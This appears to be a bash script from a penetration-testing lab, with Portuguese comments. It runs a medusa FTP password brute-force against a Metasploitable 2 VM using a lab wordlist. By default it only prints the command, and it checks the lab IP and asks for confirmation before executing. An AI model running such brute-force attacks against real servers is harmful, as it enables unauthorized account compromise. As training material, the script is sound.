#!/usr/bin/env bash
# Cenário 1 - Força bruta em FTP (Metasploitable 2, porta 21).
# Sem --executar, apenas exibe o comando. Veja docs/02-cenario-ftp.md.
set -euo pipefail
cd "$(dirname "$0")/.."
source scripts/lib_lab.sh

IP_ALVO="${IP_ALVO:-192.168.56.101}"
validar_ip_do_lab "$IP_ALVO"

COMANDO=(
  medusa
  -h "$IP_ALVO"
  -u msfadmin
  -P wordlists/passwords-lab.txt
  -M ftp
  -t 4
  -f
  -O evidencias/medusa-ftp.log
)

echo "Comando do cenário FTP:"
printf '%q ' "${COMANDO[@]}"
echo

if quer_executar "${1:-}" && exigir_confirmacao; then
  mkdir -p evidencias
  "${COMANDO[@]}"
fi
